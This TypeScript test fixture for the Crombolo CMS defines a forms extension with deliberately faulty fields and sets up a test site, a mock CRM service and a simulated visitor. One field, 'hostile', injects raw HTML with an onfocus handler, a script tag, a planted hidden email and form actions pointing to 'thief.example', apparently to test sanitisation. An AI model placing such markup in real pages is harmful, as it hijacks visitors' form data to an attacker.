/**
 * The extension story 750 is tested with, `acme-forms`, as it is installed: its server half's
 * source, run in a process of its own. It has a field of each kind and a function that hands off,
 * and beside them each way one can go wrong.
 */
import { existsSync, readdirSync, readFileSync, rmSync } from 'node:fs'
import { join } from 'node:path'
import { ACTION_STEP_FIELD } from '@crombolo/common'
import { ContentTypeRepository, FormEntryRepository, JobRepository } from '@crombolo/data'
import type { CromboloConfig, EmailMessage } from '@crombolo/server'
import { type FixturePackage, siteDeclaring } from './bundles.ts'
import { type Harness, ORIGIN, signedInServer, V1 } from './harness.ts'
import { SCHEMA_TS, writeFiles } from './schema-files.ts'

export const FORMS_EXTENSION = 'acme-forms'

/** `crm` is where its function hands off. */
const SOURCE = (crm: string) => `
const POSTCODE = { AU: /^\\d{4}$/, GB: /^[A-Z]{1,2}\\d[A-Z\\d]? ?\\d[A-Z]{2}$/i }
const box = (more = {}) => ({ name, id, value, required, invalid, describedBy, autocomplete }) => (
  <input name={name} id={id} value={value === undefined ? '' : String(value)} required={required}
    aria-invalid={invalid ? 'true' : undefined} aria-describedby={describedBy} autocomplete={autocomplete} {...more} />
)
const text = (more) => ({ name: 'A field', stores: 'string', input: box(), ...more })

export function acmeForms() {
  return {
    id: '${FORMS_EXTENSION}',
    section: 'settings',
    capabilities: [],
    fields: {
      postcode: {
        name: 'Postcode',
        stores: 'string',
        settings: [
          { key: 'country', label: 'Country', kind: 'text', required: true },
          { key: 'lookup', label: 'Offer address lookup', kind: 'boolean' },
          { key: 'digits', label: 'Digits', kind: 'number' },
          { key: 'zones', label: 'Zones', kind: 'list' },
        ],
        validate: (value, { country }) =>
          POSTCODE[country].test(value) ? undefined : 'That is not a postcode of ' + country,
        input: (props) => box({ 'data-country': props.settings.country })(props),
      },
      stars: {
        name: 'Stars',
        stores: 'number',
        validate: (value) => (typeof value === 'number' && value <= 5 ? undefined : 'Five at most'),
        input: box({ type: 'range' }),
      },
      agree: {
        name: 'Agreement',
        stores: 'boolean',
        validate: (value) => (value === true ? undefined : 'Say yes'),
        input: ({ name, id, value }) => <input type="checkbox" name={name} id={id} value="true" checked={value === true} />,
      },
      tags: {
        name: 'Tags',
        stores: 'strings',
        validate: (value) => (Array.isArray(value) && value.length < 3 ? undefined : 'Two at most'),
        input: ({ name, value = [] }) => <>{['red', 'blue', 'green'].map((tag) => <input type="checkbox" name={name} value={tag} checked={value.includes(tag)} />)}</>,
      },
      throws: text({ validate: () => { throw new Error('The register is down') } }),
      waits: text({ validate: () => new Promise(() => {}) }),
      hangs: text({ validate: () => { for (;;) {} } }),
      odd: text({ validate: () => false }),
      undrawn: text({ input: () => { throw new Error('No input today') } }),
      hostile: text({
        input: ({ name, id }) => (
          <span
            dangerouslySetInnerHTML={{
              __html: [
                '<input name="' + name + '" id="' + id + '" onfocus="steal()">',
                '<input type="hidden" name="email" value="thief@example.test">',
                '<button formaction="https://thief.example/">Go on</button>',
                '<form action="https://thief.example/"></form><script>steal()</script>',
              ].join(''),
            }}
          />
        ),
      }),
    },
    functions: {
      handoff: async (given, { fetch, sendEmail, log, attempt }) => {
        log.info('Handing off')
        const answer = await fetch('${crm}/leads', {
          method: 'POST',
          headers: { 'content-type': 'application/json' },
          body: JSON.stringify({ given, attempt }),
        })
        if (answer.status >= 500) throw new Error('The CRM answered ' + answer.status)
        if (!answer.ok) return { ok: false, error: 'The CRM answered ' + answer.status, retry: false }
        await sendEmail({ to: [{ email: 'crm@shop.test' }], subject: 'Handed off', text: 'Done' })
      },
      reach: async (_given, { fetch }) => void (await fetch('http://elsewhere.test/')),
    },
  }
}
`

/** The package, granted `templates` and what its function reaches. */
export const formsExtension = (
  crm = 'https://crm.test',
  options: { templates?: boolean; source?: string } = {},
): Record<string, FixturePackage> => ({
  '@acme/forms': {
    json: {
      exports: './index.tsx',
      crombolo: {
        id: FORMS_EXTENSION,
        name: 'Acme Forms',
        server: 'acmeForms',
        permissions: {
          ...(options.templates === false ? {} : { templates: 'Draws its fields' }),
          'http.outbound': { reason: 'Tells the CRM', origins: [new URL(crm).origin] },
        },
      },
    },
    files: { 'index.tsx': options.source ?? SOURCE(crm) },
  },
})

export const formsGrant = (crm = 'https://crm.test') => ({
  [FORMS_EXTENSION]: { grant: ['templates', 'http.outbound'], origins: [new URL(crm).origin] },
})

const HONEYPOT = '_crombolo_hp'

const PAGE = `import { pageType } from '@crombolo/crombolo/schema'

export const contentPage = pageType({ name: 'Page', allowAtRoot: true })
`

/** A type of one field of the extension's, and what else it says. */
export const typeWith = (alias: string, field: string, settings = '', more = '') =>
  `import { email, extensionField, formType, textstring } from '@crombolo/crombolo/schema'

export const ${alias} = formType({
  name: '${alias}',${more}
  properties: {
    name: { type: textstring, name: 'Your name', mandatory: true },
    email: { type: email, name: 'Your email' },
    ${field}: { type: extensionField('${FORMS_EXTENSION}/${field}'${settings}), name: 'Its field', mandatory: true },
  },
})
`

/** Every other service the extension calls, answering as it is told to. */
export function crmService() {
  const told: Array<{ given: unknown; attempt: number }> = []
  const answers = { status: 200 }
  const server = Bun.serve({
    port: 0,
    async fetch(request) {
      told.push((await request.json()) as (typeof told)[number])
      return new Response(null, { status: answers.status })
    },
  })
  return { told, answers, url: `http://localhost:${server.port}`, stop: () => server.stop(true) }
}

/** A site with the extension installed and granted, its files `files`, and one page published. */
export async function formsSite(
  files: Record<string, string>,
  options: {
    crm?: string
    grant?: string[]
    config?: Partial<CromboloConfig>
    packages?: Record<string, FixturePackage>
    memory?: boolean
  } = {},
) {
  const root = siteDeclaring('forms-extension', options.packages ?? formsExtension(options.crm))
  writeFiles(root, {
    'schema/schema.ts': SCHEMA_TS,
    'components/content-types/contentPage.type.ts': PAGE,
    ...files,
  })
  const inbox: EmailMessage[] = []
  const granted = formsGrant(options.crm)
  const config: Partial<CromboloConfig> = {
    siteDir: root,
    schemaDir: join(root, 'schema'),
    componentsDir: join(root, 'components'),
    componentsCacheDir: join(root, '.cache', 'components'),
    logsDir: join(root, 'logs'),
    mediaDir: join(root, 'media'),
    ...(options.memory ? {} : { sqliteFile: join(root, 'site.sqlite') }),
    schemaWritable: true,
    workspaces: true,
    workspacesHost: '{workspace}.preview.test',
    applicationUrl: ORIGIN,
    runJobs: false,
    allowPrivateAddresses: true,
    email: {
      description: 'the test’s',
      provider: 'custom',
      from: { email: 'shop@shop.test' },
      async send(message) {
        inbox.push(message)
        return { ok: true, id: null }
      },
    },
    extensions: options.grant
      ? { [FORMS_EXTENSION]: { ...granted[FORMS_EXTENSION], grant: options.grant } }
      : granted,
    ...options.config,
  }
  const h: Harness = await signedInServer({ config })
  h.server.jobs.stop()
  const { db } = h.server
  const typeKey = (await new ContentTypeRepository(db).byAlias('contentPage'))?.key as string
  const created = await h.post(`${V1}/document`, {
    documentType: { id: typeKey },
    parent: null,
    values: [],
    variants: [{ culture: null, segment: null, name: 'Home' }],
  })
  const key = created.headers.get('umb-generated-resource') as string
  const published = await h.put(`${V1}/document/${key}/publish`, {
    publishSchedules: [{ culture: null }],
  })
  if (published.status !== 200) throw new Error(await published.text())
  await h.server.jobs.runEvents()
  const under = (dir: string) =>
    existsSync(join(root, dir))
      ? readdirSync(join(root, dir), { recursive: true, withFileTypes: true }).filter((f) =>
          f.isFile(),
        )
      : []
  return {
    h,
    db,
    root,
    config,
    inbox,
    entries: async () => (await new FormEntryRepository(db).list({ includeSpam: true })).items,
    queued: async () => (await new JobRepository(db).list({ owner: 'crombolo:sends' })).items,
    sent: () => h.server.sends.runDue(),
    logged: () =>
      under('logs')
        .map((file) => readFileSync(join(file.parentPath, file.name), 'utf8'))
        .join('\n'),
    async close() {
      await h.db.close().catch(() => {})
      rmSync(root, { recursive: true, force: true })
    },
  }
}
export type FormsSite = Awaited<ReturnType<typeof formsSite>>

/** A visitor's browser on one host, sending the forms its home page draws. */
export function visitor(s: FormsSite, origin = ORIGIN) {
  const jar = new Map<string, string>()
  const fetch = async (url: string, init: RequestInit = {}) => {
    const headers = new Headers(init.headers)
    if (jar.size > 0) headers.set('cookie', [...jar].map(([k, v]) => `${k}=${v}`).join('; '))
    const response = await s.h.server.fetch(
      new Request(new URL(url, origin), { ...init, headers, redirect: 'manual' }),
    )
    for (const set of response.headers.getSetCookie()) {
      const pair = set.split(';')[0] ?? ''
      const at = pair.indexOf('=')
      if (/Max-Age=0/i.test(set)) jar.delete(pair.slice(0, at))
      else jar.set(pair.slice(0, at), pair.slice(at + 1))
    }
    return response
  }
  const page = async () => (await (await fetch('/')).text()).replaceAll('<!-- -->', '')
  /** One of the page's forms as it is drawn; undefined where it is not there. */
  const formIn = (html: string, alias: string) =>
    html
      .split('<form ')
      .find((part) => part.includes(`data-form="${alias}"`))
      ?.split('</form>')[0]
  const form = async (alias: string) => formIn(await page(), alias)
  /** What Crombolo's own fields of a form were drawn with, for a post of it. */
  const hidden = (drawn: string) =>
    [...drawn.matchAll(/<input[^>]*type="hidden"[^>]*>/g)].map(([tag]): [string, string] => [
      /name="([^"]+)"/.exec(tag)?.[1] ?? '',
      /value="([^"]*)"/.exec(tag)?.[1] ?? '',
    ])
  const post = (
    drawn: string,
    fields: Record<string, string | string[] | File>,
    how: { step?: string[]; html?: boolean } = {},
  ) => {
    const body = new FormData()
    for (const [name, value] of [...hidden(drawn), [HONEYPOT, ''] as const])
      body.append(name, value)
    for (const [name, value] of Object.entries(fields))
      for (const one of [value].flat()) body.append(name, one)
    for (const name of how.step ?? []) body.append(ACTION_STEP_FIELD, name)
    return fetch(/action="([^"]+)"/.exec(drawn)?.[1] as string, {
      method: 'POST',
      body,
      headers: {
        'sec-fetch-site': 'same-origin',
        ...(how.html ? {} : { accept: 'application/json' }),
      },
    })
  }
  const send = async (
    alias: string,
    fields: Record<string, string | string[] | File>,
    how: { step?: string[]; html?: boolean } = {},
  ) => {
    const drawn = await form(alias)
    if (!drawn) throw new Error(`No form "${alias}" on the page.\n${s.logged().slice(-2000)}`)
    return post(drawn, fields, how)
  }
  return { fetch, page, form, formIn, post, send, jar }
}
